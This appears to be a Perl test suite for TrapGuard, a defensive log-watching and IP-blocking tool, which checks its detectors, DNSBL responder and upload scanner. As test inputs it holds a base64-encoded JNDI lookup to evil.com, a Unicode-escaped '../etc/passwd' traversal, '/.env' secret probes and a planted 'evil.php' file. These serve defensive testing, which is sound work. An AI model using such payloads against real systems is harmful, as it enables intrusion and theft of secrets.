#!/usr/bin/env perl
use strict;
use warnings;
use FindBin qw($RealBin);
use lib "$RealBin/../lib";
use Test::More;
use File::Temp qw(tempdir);
use File::Spec ();
use File::Path qw(make_path);
use IO::Socket::INET ();
use Time::HiRes qw(sleep);
use JSON::PP ();

use TrapGuard::Config ();
use TrapGuard::IP ();
use TrapGuard::RuleEngine ();
use TrapGuard::LogParser ();
use TrapGuard::Firewall ();
use TrapGuard::Daemon ();
use TrapGuard::MasterStore ();

my $tmp      = tempdir(CLEANUP => 1);
my $cfg_dir  = File::Spec->catdir($tmp, 'etc');
my $data_dir = File::Spec->catdir($tmp, 'data');
my $log_dir  = File::Spec->catdir($tmp, 'log');
my $mdata    = File::Spec->catdir($tmp, 'mdata');
my $bin_dir  = File::Spec->catdir($tmp, 'bin');
make_path($cfg_dir, $data_dir, $log_dir, $mdata, $bin_dir);
TrapGuard::Config::write_file_atomic(File::Spec->catfile($bin_dir, 'pfctl'), "#!/bin/sh\nexit 0\n", 0755);

local $ENV{TRAPGUARD_CONFIG_DIR} = $cfg_dir;
local $ENV{TRAPGUARD_DATA_DIR}   = $data_dir;
local $ENV{TRAPGUARD_LOG_DIR}    = $log_dir;
local $ENV{TRAPGUARD_PID_FILE}   = File::Spec->catfile($tmp, 'tg.pid');
local $ENV{PATH}                 = "$bin_dir:$ENV{PATH}";

# 1. 128-bit IPv6 Prefix Trie (#1016) & Expired Allowlist Pruning (#548)
my $trie = TrapGuard::IP::compile_ipv6_trie(['2001:4860:4801::/48', '2606:4700::/32']);
ok(TrapGuard::IP::lookup_ipv6_trie($trie, '2001:4860:4801:12::44'), '128-bit IPv6 prefix trie matches inside /48');
ok(!TrapGuard::IP::lookup_ipv6_trie($trie, '2001:db8::1'), '128-bit IPv6 prefix trie rejects non-matching IPv6');

my $al_f = File::Spec->catfile($cfg_dir, 'allowlist.conf');
TrapGuard::Config::write_file_atomic($al_f, "198.51.100.1  # expires:2020-01-01\n198.51.100.2  # expires:2099-01-01\n", 0640);
is(TrapGuard::IP::prune_expired_allowlist($al_f), 1, 'prune_expired_allowlist removed 1 expired entry');
like(TrapGuard::Config::read_text_file($al_f), qr/198\.51\.100\.2/, 'future allowlist entry kept after prune');

# 2. Query De-obfuscation (\u00XX & Base64, #739) & Category Slug Migration (#1142)
my $qs_u = TrapGuard::RuleEngine::extract_query_string('/x?a=\\u002e\\u002e/etc/passwd');
like($qs_u, qr{\.\./etc/passwd}, 'extract_query_string decoded \\u00XX Unicode escapes');
my $qs_b64 = TrapGuard::RuleEngine::extract_query_string('/x?p=JHtqbmRpOmxkYXA6Ly9ldmlsLmNvbS9hfQ==');
like($qs_b64, qr/\$\{jndi:ldap:\/\/evil\.com\/a\}/, 'extract_query_string decoded base64 JNDI payload');
is(TrapGuard::RuleEngine::migrate_category_slug('ai_bots'), 'ai_scrapers', 'migrate_category_slug maps legacy slug');

# 3. LogParser loopback healthcheck short-circuit (#1036)
ok(!defined TrapGuard::LogParser::parse_line('127.0.0.1 - - [12/Dec/2026:12:00:00 +0000] "GET /healthz HTTP/1.1" 200 2 "-" "kube-probe"', 'access.log'), 'loopback /healthz short-circuited cleanly');

# 4. Cooldown persistence across restarts (#333, #1070)
my $cfg = TrapGuard::Config::defaults();
$cfg->{driver} = 'pf';
$cfg->{dry_run} = JSON::PP::false;
$cfg->{watch_dirs} = [];
$cfg->{watch_files} = [];
$cfg->{ws_flood_threshold} = 4;
$cfg->{pagination_scrape_threshold} = 5;
TrapGuard::Config::save_config($cfg, File::Spec->catfile($cfg_dir, 'config.json'));
TrapGuard::Config::write_file_atomic(File::Spec->catfile($cfg_dir, 'rules.conf'), "/.env\n", 0640);
TrapGuard::Config::write_file_atomic(File::Spec->catfile($cfg_dir, 'exclusions.conf'), "", 0640);

my $cd_f = File::Spec->catfile($data_dir, 'cooldowns.json');
my $fw1 = TrapGuard::Firewall->new(config => $cfg, data_dir => $data_dir, history_file => File::Spec->catfile($data_dir, 'blocks.jsonl'));
$fw1->{_cooldown}{'45.9.20.123'} = time();
is($fw1->save_cooldowns($cd_f), 1, 'saved 1 active cooldown entry');
my $fw2 = TrapGuard::Firewall->new(config => $cfg, data_dir => $data_dir, history_file => File::Spec->catfile($data_dir, 'blocks.jsonl'));
is($fw2->load_cooldowns($cd_f), 1, 'restored 1 cooldown entry across restart');
ok($fw2->in_cooldown('45.9.20.123'), 'restored IP stays in cooldown');

# 5. Daemon: WebSocket flood (#721/#1195) & Pagination velocity scrape (#1163)
my $paths = TrapGuard::Config::default_paths();
my $d = TrapGuard::Daemon->new(paths => $paths, server_ip_files => []);
my $t = 1765500000;
my $r_ws;
for (1 .. 4) {
    $r_ws = $d->process_line('45.9.20.80 - - [12/Dec/2026:12:00:00 +0000] "GET /socket.io/?EIO=4 HTTP/1.1" 400 0 "-" "Mozilla/5.0"', 'ex.com', $t);
}
ok($r_ws && $r_ws->{status} eq 'blocked' && $r_ws->{record}{rule} =~ /\Aws-flood:/, 'WebSocket handshake flood detector triggered ban');

my $r_pg;
for my $p (1 .. 5) {
    $r_pg = $d->process_line("45.9.20.81 - - [12/Dec/2026:12:00:00 +0000] \"GET /catalog?page=$p HTTP/1.1\" 200 500 \"-\" \"Mozilla/5.0\"", 'ex.com', $t);
}
ok($r_pg && $r_pg->{status} eq 'blocked' && $r_pg->{record}{rule} =~ /\Apagination-scrape:/, 'headless pagination velocity scraper triggered ban');

# 6. MasterStore: Zero-leak feed verification (#1237-#1239), Hygiene (#1439), GDPR purge (#899), Fleet Compliance (#1431/#1433)
my $ms = TrapGuard::MasterStore->new(data_dir => $mdata);
for my $safe_ip (qw(66.249.66.1 40.77.167.5 17.58.100.1 104.16.1.1 10.0.0.5 127.0.0.1 192.168.1.5)) {
    my ($prot) = $ms->is_protected_ip($safe_ip);
    ok($prot, "MasterStore hard-protects $safe_ip from ever entering published feeds");
}
$ms->ingest_events([{
    ip => '45.9.20.200', action => 'permanent', rule => '.env', path => '/.env',
    method => 'GET', status => 404, ts => time(), source => 'logwatcher',
    log_source_hash => ('d' x 64),
    log_excerpt => '45.9.20.200 - - [12/Dec/2026:12:00:00 +0000] "GET /.env HTTP/1.1" 404 100 "-" "Mozilla/5.0"',
}], node => 'n1');
my $hyg = $ms->run_data_hygiene();
ok(ref($hyg) eq 'HASH' && defined $hyg->{pruned_nonces}, 'MasterStore::run_data_hygiene succeeded');
my $fca = $ms->fleet_compliance_audit();
ok(ref($fca) eq 'HASH' && defined $fca->{total_nodes}, 'MasterStore::fleet_compliance_audit returned structured report');
is($ms->purge_old_daily_logs(90), 0, 'purge_old_daily_logs keeps fresh daily archives');

# 7. Lightweight UDP DNSBL Responder live query test (#289, #1410)
my $uprobe = IO::Socket::INET->new(LocalAddr => '127.0.0.1', LocalPort => 0, Proto => 'udp');
my $dport  = $uprobe->sockport;
close $uprobe;
my $dnsbl_bin = File::Spec->catfile($RealBin, '..', 'bin', 'trapguard-dnsbl');
system(qq{"$^X" "$dnsbl_bin" --host 127.0.0.1 --port $dport --zone bl.trapguard.test --data-dir "$mdata" >/dev/null 2>&1 &});
require Time::HiRes;
my $qname_wire = join('', map { chr(length($_)) . $_ } qw(200 20 9 45 bl trapguard test)) . "\x00";
my $query_pkt  = pack('nnnnnn', 0x1234, 0x0100, 1, 0, 0, 0) . $qname_wire . pack('nn', 1, 1);
my $resp_pkt = '';
for (1 .. 15) {
    Time::HiRes::sleep(0.15);
    my $cli = IO::Socket::INET->new(PeerAddr => '127.0.0.1', PeerPort => $dport, Proto => 'udp', Timeout => 1) or next;
    $cli->send($query_pkt);
    my $rin = ''; vec($rin, fileno($cli), 1) = 1;
    if (select($rin, undef, undef, 0.35)) {
        my $buf = '';
        $cli->recv($buf, 512);
        if (defined $buf && length($buf) >= 16) {
            $resp_pkt = $buf;
            close $cli;
            last;
        }
    }
    close $cli;
}
system("pkill -f 'trapguard-dnsbl --host 127.0.0.1 --port $dport' >/dev/null 2>&1");
ok(length($resp_pkt) >= 16, 'trapguard-dnsbl answered live UDP DNSBL query');
my ($rid, $rflags, $rqd, $ran) = unpack('nnnn', substr($resp_pkt, 0, 8));
is($rid, 0x1234, 'DNSBL response matched query ID');
is($ran, 1, 'DNSBL returned 1 A record (127.0.0.2) for blocked IP 45.9.20.200');
is(join('.', unpack('C4', substr($resp_pkt, -4))), '127.0.0.2', 'DNSBL returned 127.0.0.2 listing address');

# 8. CLI: prune-allowlist, learn, scan-uploads
my $ctl = File::Spec->catfile($RealBin, '..', 'bin', 'trapguard-ctl');
my $run_ctl = sub {
    open my $fh, '-|', $^X, '-I', File::Spec->catdir($RealBin, '..', 'lib'), $ctl, @_ or die $!;
    local $/; my $o = <$fh>; close $fh;
    return ($? >> 8, $o // '');
};
my $up_dir = File::Spec->catdir($tmp, 'site', 'wp-content', 'uploads');
make_path($up_dir);
TrapGuard::Config::write_file_atomic(File::Spec->catfile($up_dir, 'evil.php'), "<?php echo 1; ?>\n", 0644);
my ($rc_up, $out_up) = $run_ctl->('scan-uploads', File::Spec->catdir($tmp, 'site'), '--json');
is($rc_up, 1, 'scan-uploads exits 1 when suspicious PHP found in /uploads/');
like($out_up, qr/evil\.php/, 'scan-uploads flagged evil.php inside /uploads/');

my $learn_log = File::Spec->catfile($tmp, 'learn.log');
TrapGuard::Config::write_file_atomic($learn_log, '45.9.20.1 - - [12/Dec/2026:12:00:00 +0000] "GET /.env HTTP/1.1" 200 50 "-" "Mozilla/5.0"' . "\n", 0644);
my ($rc_ln, $out_ln) = $run_ctl->('learn', $learn_log, '--json');
is($rc_ln, 0, 'trapguard-ctl learn --json exits 0');
like($out_ln, qr/domain:learn:\/\.env/, 'learn suggested exclusion for HTTP 200 matched path');

done_testing();
